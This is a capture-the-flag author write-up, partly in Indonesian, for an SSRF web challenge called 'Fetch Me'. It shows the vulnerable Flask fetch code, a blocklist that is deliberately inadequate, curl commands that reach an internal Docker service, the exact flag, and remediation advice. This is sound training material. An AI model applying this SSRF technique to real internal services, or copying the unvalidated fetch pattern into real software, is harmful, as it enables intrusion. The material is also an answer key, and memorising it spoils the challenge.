# AUTHOR_WRITEUP — Fetch Me (Challenge 08)

## 1. Challenge Overview
Web fetcher `/fetch` POST param `url` melakukan `requests.get(url)` server-side. Ada service internal `internal:5001` tidak di-expose ke host (hanya di docker network). Flag ada di `internal:5001/admin/flag`.

## 2. Intended Vulnerability
SSRF — server-side request forgery to internal service via docker DNS.

## 3. Vulnerable Code
`web/app.py:/fetch`:
```python
resp = requests.get(url, timeout=4, allow_redirects=False)
return render_template_string(HOME, fetched=f"[{resp.status_code}] {body}", ...)
```
No allowlist. Only naive blocklist: `169.254.169.254`, `metadata.google`. No block for `internal`, `localhost`, `127.0.0.1`, `internal:5001`.

## 4. Why it is Vulnerable
`url` user-controlled flows directly to `requests.get`. Docker network `owlbatch` allows `web` to resolve `internal` host. Attacker can SSRF to `http://internal:5001/status` dan `http://internal:5001/admin/flag`. Internal service not reachable from host (no ports mapping), hanya via SSRF.

## 5. Intended Attack Path
```
GET / → POST /fetch url=https://example.com (works)
   → try http://internal:5001/ → leaks {"service":"owl-internal", hint:"try /status"}
   → POST /fetch url=http://internal:5001/status → lists endpoints
   → POST /fetch url=http://internal:5001/admin/flag → {"flag":"OWL{...}"}
```

## 6. Example Exploitation
```bash
# recon
curl -X POST -d "url=http://internal:5001/" http://localhost:8008/fetch
curl -X POST -d "url=http://internal:5001/status" http://localhost:8008/fetch
# flag
curl -X POST -d "url=http://internal:5001/admin/flag" http://localhost:8008/fetch
# → OWL{ssrf_t0_1nt3rn4l_s3rv1c3_f3tch3d_4a1c9e}
```
Alternatives: `http://internal:5001/admin/flag`, `http://internal/admin/flag` (Flask default 5001 only). `http://internal:5001/health` ok. `localhost` does NOT point to internal service (web container localhost = itself).

## 7. Flag Location
`/app/flag.txt` inside `internal` container, served at `GET /admin/flag` JSON. Flag: `OWL{ssrf_t0_1nt3rn4l_s3rv1c3_f3tch3d_4a1c9e}`. Not on host-accessible port.

## 8. Expected Result
Peserta enumerate internal → flag JSON via SSRF.

## 9. Difficulty Reasoning
Medium: tidak langsung `localhost` memberikan flag; butuh recon `/status` hint lalu enumerate `/admin/flag`. Blocklist kecil misleading tapi tidak menghalangi `internal`. Lebih susah dari blind fetch.

## 10. Remediation
- Allowlist outbound hosts. Block internal ranges (10/8, 172.16/12, 192.168/16, localhost), block docker DNS names.
- Use egress proxy, disable following redirects to internal, validate URL via `urlparse` + `socket.gethostbyname` + IP checks.
- Place internal services on separate network not reachable from web.
